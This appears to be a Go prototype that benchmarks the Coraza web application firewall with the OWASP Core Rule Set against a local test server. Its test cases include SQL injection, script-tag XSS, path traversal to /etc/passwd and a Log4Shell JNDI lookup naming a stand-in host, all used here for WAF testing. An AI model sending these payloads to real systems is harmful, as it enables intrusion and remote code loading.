// Prototype: Coraza with the OWASP Core Rule Set in front of a web server (CI, FreeBSD, started by hand).
package main

import (
	"fmt"
	"net/http"
	"net/http/httptest"
	"net/http/httputil"
	"net/url"
	"runtime"
	"strings"
	"time"

	coreruleset "github.com/corazawaf/coraza-coreruleset/v4"
	"github.com/corazawaf/coraza/v3"
	txhttp "github.com/corazawaf/coraza/v3/http"
)

func main() {
	back := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) { fmt.Fprint(w, strings.Repeat("<p>hello</p>", 4000)) }))
	u, _ := url.Parse(back.URL)
	waf, err := coraza.NewWAF(coraza.NewWAFConfig().WithRootFS(coreruleset.FS).WithDirectives("Include @coraza.conf-recommended\nInclude @crs-setup.conf.example\nInclude @owasp_crs/*.conf\nSecRuleEngine On\n"))
	if err != nil {
		panic(err)
	}
	var m runtime.MemStats
	runtime.GC()
	runtime.ReadMemStats(&m)
	fmt.Println("memory MB", m.Sys>>20)
	front := httptest.NewServer(txhttp.WrapHandler(waf, httputil.NewSingleHostReverseProxy(u)))
	plain := httptest.NewServer(httputil.NewSingleHostReverseProxy(u))
	ask := func(base, path, body string) int {
		m := "GET"
		var b *strings.Reader = strings.NewReader(body)
		if body != "" {
			m = "POST"
		}
		r, _ := http.NewRequest(m, base+path, b)
		r.Header.Set("User-Agent", "Mozilla/5.0")
		r.Header.Set("Accept", "*/*")
		if body != "" {
			r.Header.Set("Content-Type", "application/x-www-form-urlencoded")
		}
		a, err := http.DefaultClient.Do(r)
		if err != nil {
			return -1
		}
		buf := make([]byte, 65536)
		for {
			if _, e := a.Body.Read(buf); e != nil {
				break
			}
		}
		a.Body.Close()
		return a.StatusCode
	}
	for _, c := range [][2]string{{"/index.html?q=hallo+welt", ""}, {"/?id=1%27%20OR%20%271%27=%271%27--", ""}, {"/?q=%3Cscript%3Ealert(1)%3C/script%3E", ""}, {"/?f=../../../../etc/passwd", ""}, {"/login", "user=a&pw=1' UNION SELECT password FROM users--"}, {"/login", "user=anna&text=Gruss+aus+Koeln"}, {"/?x=$%7Bjndi:ldap://evil/a%7D", ""}} {
		fmt.Println(ask(front.URL, c[0], c[1]), c)
	}
	for name, base := range map[string]string{"plain": plain.URL, "waf": front.URL} {
		t := time.Now()
		for i := 0; i < 500; i++ {
			ask(base, "/index.html?q=hallo", "")
		}
		fmt.Println(name, time.Since(t)/500)
	}
}
